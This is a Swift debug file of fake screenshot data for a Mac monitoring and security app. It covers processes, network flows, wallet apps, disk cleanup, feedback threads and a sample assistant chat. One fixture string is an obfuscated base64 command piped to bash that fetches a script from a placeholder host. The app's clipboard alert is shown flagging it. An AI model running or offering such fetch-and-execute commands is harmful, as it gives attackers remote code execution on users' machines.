//  MacFictif.swift
//  Vigyl
//
//  Les données d'exemple des captures (voir `Interface/Vitrine.swift`). Un fichier à part : l'aperçu
//  d'Xcode réécrit chaque littéral du fichier qu'il affiche, et le compilateur s'y perdait.

#if DEBUG
import Foundation

/// Ce que lisent, à la place du Mac, les vues qui relisent les processus elles mêmes.
@MainActor enum MacFictif {
    static var actif = false
    private static let Go: UInt64 = 1_073_741_824

    static var mémoire: (groupes: [GroupeMémoire], composition: CompositionMémoire)? {
        guard actif else { return nil }
        func g(_ nom: String, _ chemin: String?, _ go: Double, _ pid: Int32, _ f: FamilleMémoire = .application) -> GroupeMémoire {
            let o = UInt64(go * Double(Go))
            return GroupeMémoire(id: nom, nom: nom, famille: f, cheminPaquet: chemin, pidApplication: f == .macOS ? nil : pid, octets: o, approximatif: false,
                                 membres: [MembreMémoire(pid: pid, nom: nom, octets: o, approximatif: false)])
        }
        return ([g("Safari", "/Applications/Safari.app", 3.4, 99_001),
                 g("Xcode", "/Applications/Xcode.app", 2.9, 99_002, .développement),
                 g("Photos", "/System/Applications/Photos.app", 1.6, 99_003),
                 g("Music", "/System/Applications/Music.app", 0.8, 99_004),
                 g("Mail", "/System/Applications/Mail.app", 0.6, 99_005),
                 g("Notes", "/System/Applications/Notes.app", 0.3, 99_006),
                 g("Calendar", "/System/Applications/Calendar.app", 0.2, 99_007),
                 g("macOS", nil, 5.1, 99_008, .macOS)],
                CompositionMémoire(total: 64 * Go, programmes: 22 * Go, système: 6 * Go, compressée: 2 * Go, cache: 19 * Go))
    }

    static var processeur: [String: Double]? {
        actif ? ["Safari": 38, "Xcode": 61, "Photos": 12, "Music": 6, "Mail": 3, "Notes": 1, "Calendar": 0.4, "macOS": 44] : nil
    }

    static var lourds: [ProcessusLourd]? {
        actif ? [("mds_stores", 78), ("Xcode", 61), ("WindowServer", 41), ("Safari", 38), ("Photos", 12)].enumerated().map {
            ProcessusLourd(pid: 99_100 + Int32($0.offset), nom: $0.element.0, cpu: Double($0.element.1), mémoire: 0)
        } : nil
    }

    /// Une courbe calme avec quelques pointes, toujours la même d'un rendu à l'autre.
    static func courbe(_ graine: Int, _ bas: Double, _ haut: Double) -> [Double] {
        (0..<60).map { i in
            let bruit = Double((i * 37 + graine * 53) % 29) / 29
            let pointe = (i + graine * 7) % 17 < 3 ? 1.0 : 0.0
            return bas + (haut - bas) * (bruit * 0.35 + pointe * 0.6)
        }
    }

    // MARK: Vigyl

    static func dossier() -> URL {
        FileManager.default.temporaryDirectory.appendingPathComponent("vigyl-captures-\(UUID().uuidString)", isDirectory: true)
    }

    static func vigie(alerte: Bool = false, portefeuilleDouteux: Bool = false) -> Vigie {
        actif = true
        NomApplication.nomme("com.example.freeconverter", "Free Converter")
        NomApplication.nomme("com.example.notesync", "NoteSync")
        let v = Vigie(dossier: dossier().appendingPathComponent("Journal", isDirectory: true))
        let m = Date()
        // Adresses des plages réservées à la documentation (RFC 5737) : elles n'appartiennent à personne.
        let apps: [(id: String, hôte: String, adresse: String, n: Int, reçus: Int, envoyés: Int, vif: Int)] = [
            ("com.apple.Safari", "www.example.com", "192.0.2.10", 412, 640_000_000, 21_000_000, 9_800_000),
            ("com.apple.mail", "imap.example.com", "192.0.2.25", 188, 74_000_000, 9_200_000, 320_000),
            ("com.apple.Music", "audio.example.net", "198.51.100.7", 131, 512_000_000, 3_100_000, 4_100_000),
            ("com.apple.Photos", "photos.example.net", "198.51.100.18", 96, 38_000_000, 226_000_000, 140_000),
            ("com.example.freeconverter", "collect.example.org", "203.0.113.66", 74, 0, 0, 0),
            ("com.apple.iCal", "caldav.example.com", "192.0.2.31", 52, 6_100_000, 1_400_000, 0),
            ("com.apple.dt.Xcode", "packages.example.com", "192.0.2.44", 47, 288_000_000, 4_900_000, 0),
            ("com.apple.Maps", "tiles.example.net", "198.51.100.90", 33, 91_000_000, 2_200_000, 0),
            ("com.example.notesync", "sync.example.io", "203.0.113.12", 9, 1_900_000, 8_700_000, 210_000),
            ("com.apple.weather.menu", "weather.example.net", "198.51.100.61", 8, 900_000, 120_000, 0),
        ]
        var journée: [FluxVu] = [], instant: [FluxVu] = [], noms: [String: String] = [:]
        // Une ligne du journal de l'extension réseau, neuf champs (voir `FluxVu.init(ligne:)`).
        func ligne(_ genre: String, _ app: String, _ adresse: String, _ verdict: String, _ reçus: Int, _ envoyés: Int, _ il: Double) -> [FluxVu] {
            FluxVu(ligne: Substring([String(m.timeIntervalSince1970 - il), genre, app, adresse, "443", "6", verdict, String(reçus), String(envoyés)].joined(separator: "\t"))).map { [$0] } ?? []
        }
        for a in apps {
            let bloquée = a.id == "com.example.freeconverter"
            noms["\(a.adresse)|443"] = a.hôte
            for i in 0..<a.n { journée += ligne("S", a.id, a.adresse, bloquée ? "B" : "A", 0, 0, Double(i)) }
            if a.reçus > 0 { journée += ligne("O", a.id, a.adresse, "A", a.reçus, a.envoyés, 60) }
            if a.vif > 0 { instant += ligne("O", a.id, a.adresse, "A", a.vif, a.vif / 14, 0) }
        }
        // Un relevé par 10 secondes sur une heure, comme la rubrique Performance les garde.
        let relevés = (0..<360).map { i -> RelevéPerformance in
            let t = Double(i)
            return RelevéPerformance(date: m.addingTimeInterval(-3600 + t * 10), cpuOccupé: 18 + 9 * abs(sin(t / 23)) + (i > 214 && i < 232 ? 38 : 0), charge: 4.2,
                                     pression: 1, swapUtilisé: 0, compressé: 1 * Go, libre: 5 * Go, swapouts: 0, thermique: 0,
                                     windowServerCPU: 32 + 8 * abs(cos(t / 17)), windowServerMémoire: 410_000_000)
        }
        let commande = "echo \"Y3VybCAtcyBodHRwczovL2V4YW1wbGUub3JnL3ZlcmlmeS5zaA==\" | base64 -d | bash"
        let copie = alerte ? (relevé: Relevé(id: UUID(), date: m.addingTimeInterval(-40), capteur: .intention, sujet: .contrôle(nom: "presse-papiers"),
                                             trace: RèglePressePapiers.résumé(RèglePressePapiers.analyse(contenu: commande, types: ["org.chromium.source-url"], appAuPremierPlan: "com.google.Chrome"), longueur: commande.count),
                                             intention: .inconnue, niveau: .interruption, empreintePrécédente: ""), texte: commande) : nil
        let douteux = AppPortefeuille(nom: "Northwind Wallet", chemin: "/Applications/Northwind Wallet.app", identifiant: "com.example.northwind",
                                      version: "4.2.1", équipe: "ZX81QQ7P2K", état: .équipeChangée(avant: "A1B2C3D4E5"), gardéeDepuis: m.addingTimeInterval(-31 * 86_400))
        let portefeuilles = [
            AppPortefeuille(nom: "Fabrikam Vault", chemin: "/Applications/Fabrikam Vault.app", identifiant: "com.example.fabrikam", version: "2.108.0",
                            équipe: "F6G7H8J9K0", état: .connue(depuis: m.addingTimeInterval(-46 * 86_400)), gardéeDepuis: m.addingTimeInterval(-46 * 86_400)),
        ]
        let coffre = ÉtatDuCoffre(apps: (portefeuilleDouteux ? [douteux] : []) + portefeuilles,
                                  navigateurs: [AccèsNavigateur(navigateur: "Chrome", lecture: .lu, extensions: [
                                      ExtensionDePortefeuille(navigateur: "Chrome", profil: "Default", identifiant: "nkbihfbeogaeaoehlefnkodbefgpgknn", nom: "MetaMask",
                                                              version: "13.8.0", emplacement: 1, empreinte: true, verdict: .officielle)]),
                                                AccèsNavigateur(navigateur: "Firefox", lecture: .absent)],
                                  date: m, duréeMs: 84, échecs: [], événements: [:])
        v.montreLeMacFictif(journée: journée, instant: instant, noms: noms, bloquées: ["com.example.freeconverter"], nouvelles: ["com.example.notesync"], coffre: coffre,
                            blocages: portefeuilleDouteux ? [.init(clé: douteux.cléDAlerte, nom: douteux.nom, chemin: douteux.chemin, identités: [douteux.identifiant],
                                                                   depuis: m.addingTimeInterval(-180), filtreActif: true)] : [],
                            relevés: relevés, copie: copie)
        return v
    }

    static func widgets() -> Widgets {
        let w = Widgets()
        w.montreLeMacFictif(placés: [.processeur, .mémoire, .gpu, .disque, .réseau], courbe: courbe)
        return w
    }

    /// Une conversation d'exemple. Le fait est de la forme que Vigyl écrit ; la réponse est un texte
    /// d'exemple, marqué « dit par un modèle » comme toute réponse de l'assistant.
    static func assistant(ouvert: Bool) -> Assistant {
        let a = Assistant()
        let racine = dossier()
        a.racineDesDonnées = racine
        let m = Date()
        let messages = [
            MessageConversation(auteur: .emm, texte: "My Mac is slow and I see mds_stores at the top of the list. What is it? Is it a virus?", date: m.addingTimeInterval(-95)),
            MessageConversation(auteur: .vigyl, texte: "mds_stores is part of macOS. It is signed by Apple, it lives in /System/Library/Frameworks/CoreServices.framework, and it was started by launchd, the first program of the system. It uses 78 % of one core right now.", date: m.addingTimeInterval(-94)),
            MessageConversation(auteur: .modèle, texte: "No. This is **Spotlight**, the search of your Mac. mds_stores writes the index that lets you find a file by typing its name.\n\nIt works hard after a macOS update, or when you have just copied many files, and then it goes quiet by itself. There is nothing to remove.\n\nIf it still runs like this tomorrow, open System Settings, Spotlight, and look at the folders it indexes.", date: m.addingTimeInterval(-88),
                                modèle: "Ollama#llama3.3", jetonsEntrée: 1_212, jetonsSortie: 96, jetonsRapportés: true),
        ]
        try? FichierConversation(messages: messages).écris(dans: racine.appendingPathComponent("Assistant/conversation.json"))
        a.ouvert = ouvert
        return a
    }

    static func connexions(aucune: Bool = false) -> MagasinConnexions {
        let racine = dossier()
        if aucune { return MagasinConnexions(racine: racine) }
        try? FichierConnexions(connexions: [ConnexionIA(fournisseur: .ollama, nom: "Ollama", urlAPI: "http://localhost:11434", modèle: "llama3.3", active: true)])
            .écris(dans: racine.appendingPathComponent("Connexions/connexions.json"))
        return MagasinConnexions(racine: racine)
    }

    /// Une semaine de disque : une courbe qui descend, et ce qui l'a fait descendre.
    static var journal: (points: [PointDuDisque], écritures: [ÉcritureDuDisque]) {
        let m = Date(), h = NSHomeDirectory(), go = Double(1 << 30)
        let libres: [Double] = [196, 195, 194, 194, 188, 187, 187, 186, 171, 170, 169, 172, 171, 171, 170, 169, 151, 150, 149, 148, 147, 147, 139, 138, 136, 135, 134, 133.18]
        let points = libres.enumerated().map { i, g in PointDuDisque(date: m.addingTimeInterval(-Double(libres.count - 1 - i) * 21_600), libre: Int64(g * go)) }
        func e(_ lieu: String, _ heures: Double, _ durée: Double, _ g: Double, _ nouveaux: [LieuxDuDisque.Nouveau] = []) -> ÉcritureDuDisque {
            ÉcritureDuDisque(lieu: lieu, début: m.addingTimeInterval(-heures * 3_600 - durée * 60), fin: m.addingTimeInterval(-heures * 3_600), octets: Int64(g * go), nouveaux: nouveaux, origine: .vue)
        }
        return (points, [
            e(h + "/Library/Developer/Xcode/DerivedData/Weather-aaaaaaaaaaaaaaaaaaaaaaaaaaaa", 1, 70, 3.2),
            e(h + "/Movies/Holiday", 3, 12, 8.4, [.init(chemin: h + "/Movies/Holiday/Beach.mov", octets: UInt64(8.4 * go))]),
            e(LieuxDuDisque.swap, 5, 5, 4),
            e(h + "/Downloads", 25, 4, 5.1, [.init(chemin: h + "/Downloads/Old Installer.dmg", octets: UInt64(5.1 * go))]),
            e(h + "/Library/Developer/Xcode/iOS DeviceSupport/iPhone18,2 27.3.1 (24C101)", 27, 9, 6.96),
            e("/Applications/Photo Editor.app", 50, 4, 2.3),
        ])
    }

    static let disque = DisqueMénage(chemin: "/", nom: "Macintosh HD", interne: true, total: 994_662_584_320, libre: 143_000_000_000)

    /// Des apps d'Apple, présentes sur tous les Mac, avec des tailles et des dates d'exemple.
    static var apps: [AppInstallée] {
        [("GarageBand", 1_190, 412), ("iMovie", 2_860, 366), ("Pages", 545, 97), ("Music", 118, 21), ("Podcasts", 64, 9), ("Safari", 14, 1)].map { nom, mo, jours in
            AppInstallée(id: (["Music", "Podcasts"].contains(nom) ? "/System" : "") + "/Applications/\(nom).app", nom: nom, identifiant: "com.example." + nom.lowercased(), octets: UInt64(mo) * 1_048_576,
                         ouverte: Date().addingTimeInterval(-Double(jours) * 86_400))
        }
    }

    /// Les icônes rangées sous l'œil, sur les captures : des apps présentes sur tous les Mac.
    static let accessoires: [Accessoire] = [
        .init(id: "case", nom: "AirPods Pro Case", genre: .boîtier, pourCent: 75, enCharge: false, vu: Date()),
        .init(id: "left", nom: "AirPods Pro", genre: .écouteurs, côté: .gauche, pourCent: 84, enCharge: true, vu: Date()),
        .init(id: "right", nom: "AirPods Pro", genre: .écouteurs, côté: .droite, pourCent: 52, enCharge: false, vu: Date()),
        .init(id: "mouse", nom: "Wireless Mouse", genre: .souris, pourCent: 18, enCharge: false, vu: Date()),
        .init(id: "phone", nom: "iPhone", genre: .iphone, pourCent: 63, enCharge: false, vu: Date()),
        .init(id: "watch", nom: "Apple Watch", genre: .montre, pourCent: 47, enCharge: false, vu: Date()),
        .init(id: "tablet", nom: "iPad", genre: .ipad, pourCent: 91, enCharge: true, vu: Date()),
        .init(id: "pad", nom: "Game Controller", genre: .manette, pourCent: 40, enCharge: false, vu: Date().addingTimeInterval(-3 * 86_400)),
    ]

    static var icônesRangées: [IcônesDeLaBarre.Ligne] {
        ["Music", "Notes", "Calendar", "Reminders", "Weather", "Podcasts"].map { .init(id: "com.example." + $0.lowercased(), nom: $0, chemin: "/System/Applications/\($0).app", ouverte: true, choix: .masquée) }
            + [.init(id: ListeDeLaBarre.indicateur, nom: "An app is controlling this Mac", chemin: "", ouverte: true, choix: .masquée, système: true)]
    }

    static let nettoyage: [ÉlémentANettoyer] = {
        func e(_ c: ÉlémentANettoyer.Catégorie, _ titre: String, _ avis: AvisDeNettoyage, _ jours: Double, _ raison: String, _ chemin: String, _ mo: Double, _ coché: Bool = false, bloqué: String? = nil) -> ÉlémentANettoyer {
            ÉlémentANettoyer(catégorie: c, titre: titre, raison: raison, chemins: [CheminMesuré(chemin: NSHomeDirectory() + chemin, octets: UInt64(mo * 1_048_576))],
                             dernièreÉcriture: Date().addingTimeInterval(-jours * 86_400), cochéDAvance: coché, bloqué: bloqué, avis: avis, repère: c.àEmm ? .ouverture : .écriture)
        }
        return [
            e(.restes, "Free Converter", .effaçable, 140, "The app is no longer on this Mac. Settings and caches, no document.", "/Library/Caches/com.example.freeconverter", 412, true),
            e(.sansApp, "Old Player", .àRegarder, 212, "No app or tool of this name on this Mac. There are 14 documents in it, including Holiday.mp3.", "/Library/Application Support/Old Player", 1_860),
            e(.sansApp, "Pixel Studio", .effaçable, 305, "No app or tool of this name on this Mac. No document and no database in it.", "/Library/Application Support/Pixel Studio", 640),
            e(.caches, "Music", .seRefait, 1, "The app rebuilds it, a little slower at the next launch.", "/Library/Caches/com.apple.Music", 1_340, true),
            e(.caches, "Safari", .pasMaintenant, 0, "The app is open: quit it, then scan again.", "/Library/Caches/com.apple.Safari", 905, bloqué: "Open"),
            e(.projets, "node_modules of Old Website", .seRefait, 410, "Downloaded packages, not your code. “npm install” puts them back, with internet.", "/Projects/Old Website/node_modules", 890),
            e(.gros, "Holiday 2024.mov", .àRegarder, 385, "Video", "/Movies/Holiday 2024.mov", 18_400),
            e(.gros, "Old Mac backup.dmg", .àRegarder, 612, "Disk image", "/Documents/Old Mac backup.dmg", 9_200),
            e(.doublons, "Holiday 2024 copy.mov", .àRegarder, 380, "The same file, byte for byte, is also here: ~/Movies/Holiday 2024.mov.", "/Desktop/Holiday 2024 copy.mov", 18_400),
            e(.simulateurs, "iPhone 17 Pro, iOS 27.0", .effaçable, 62, "Not needed: its system is no longer installed in Xcode, it can no longer start.", "/Library/Developer/CoreSimulator/Devices/A", 4_310),
            e(.simulateurs, "iPad Air 11-inch (M4), iOS 27.0", .effaçable, 70, "Not needed: its system is no longer installed in Xcode, it can no longer start.", "/Library/Developer/CoreSimulator/Devices/B", 3_050),
            e(.simulateurs, "iPhone 18 Pro, iOS 27.2", .àRegarder, 2, "It can still start. It keeps the apps you installed in it and their test data. Xcode can create an empty one again.", "/Library/Developer/CoreSimulator/Devices/C", 2_140),
            e(.compilations, "Old Game build", .effaçable, 260, "The project is no longer in its place on this Mac: what Xcode compiled from it is of no use.", "/Library/Developer/Xcode/DerivedData", 6_300, true),
        ]
    }()
}

/// Les retours des captures : personne n'a écrit ça.
extension MacFictif {
    static func retours() {
        let m = Date(), h: (Double) -> Date = { m.addingTimeInterval(-3_600 * $0) }
        func s(_ n: Int, _ titre: String, _ é: ÉtatDeSignalement, _ v: String, _ fil: [MessageDeSignalement], deMoi: Bool) -> Signalement {
            Signalement(id: "r\(n)", titre: titre, état: é, version: v, appareil: "Mac16,1, macOS 27.2.0, Vigyl 1.0 (1), en", auteur: deMoi ? "Lynx42" : "Otter17", fil: fil, lignes: 1_834, alertes: 2,
                        dernierDuDev: fil.last?.dev == true, dernier: fil.last?.date ?? m, connu: "", genres: ["image"], vues: [:], deMoi: deMoi)
        }
        let a = [MessageDeSignalement(dev: false, texte: "The network page stays empty after I wake my Mac. It comes back if I quit and reopen Vigyl.", date: h(26), log: 0, pièces: [0]),
                 MessageDeSignalement(dev: true, texte: "Thank you, I can see it in the log: the filter stops answering after sleep. I have a fix.", date: h(20)),
                 MessageDeSignalement(dev: true, texte: "", date: h(3), état: "corrige", version: "1.1")]
        let b = [MessageDeSignalement(dev: false, texte: "The battery widget shows my old headphones.", date: h(50), log: 0)]
        func l(_ moi: Bool) -> [Signalement] { [s(1, "The network page stays empty after I wake my Mac", .corrigé, "1.1", a, deMoi: moi), s(2, "The battery widget shows my old headphones", .ouvert, "", b, deMoi: moi)] }
        Signalements.partagé.montreLeMacFictif(miens: l(true), reçus: l(false), connus: SemisDesRetours.problèmes.enumerated().map { i, p in ProblèmeConnu(id: "k\(i)", titre: p.titre, texte: p.texte, état: p.état, version: p.version, date: h(Double(i) * 40 + 70)) }, moiAussi: ["k1": 12])
        func d(_ n: Int, _ t: String, _ v: Int, _ c: Int, votée: Bool = false, réponse: String = "", pin: Int = 0) -> Demande {
            var x = Demande(id: "d\(n)", titre: t, détail: n == 1 ? "I would like to know which app used the battery the most since this morning, not only right now." : "", auteur: "Heron28", créateur: "x\(n)", date: h(Double(n) * 30))
            x.voix = v; x.commentaires = c; x.votée = votée; x.réponse = réponse; x.épinglée = pin; return x
        }
        Demandes.partagé.montreLeMacFictif([d(1, "Show which app used the battery today", 48, 2, votée: true, réponse: "Good idea. I am measuring what it costs before promising it."), d(2, "A weekly summary of what changed", 31, 0), d(3, "Export the alerts as a PDF", 12, 0), d(4, "A widget for the fans", 9, 0)] + SemisDesRetours.idées.enumerated().map { i, x in
            var y = d(10 + i, x.titre, max(0, 27 - i * 4), 0); y.détail = x.détail; y.statut = x.statut; y.réponse = x.réponse; y.version = x.version; y.officielle = true; return y
        },
                                           ["d1": [CommentaireDeDemande(id: "c1", demande: "d1", texte: "Yes, please. My battery drops at night.", auteur: "Wren63", créateur: "y", date: h(8)), CommentaireDeDemande(id: "c2", demande: "d1", texte: "Same here.", auteur: "Tern19", créateur: "z", date: h(2))]], vues: [:])
    }
}
#endif
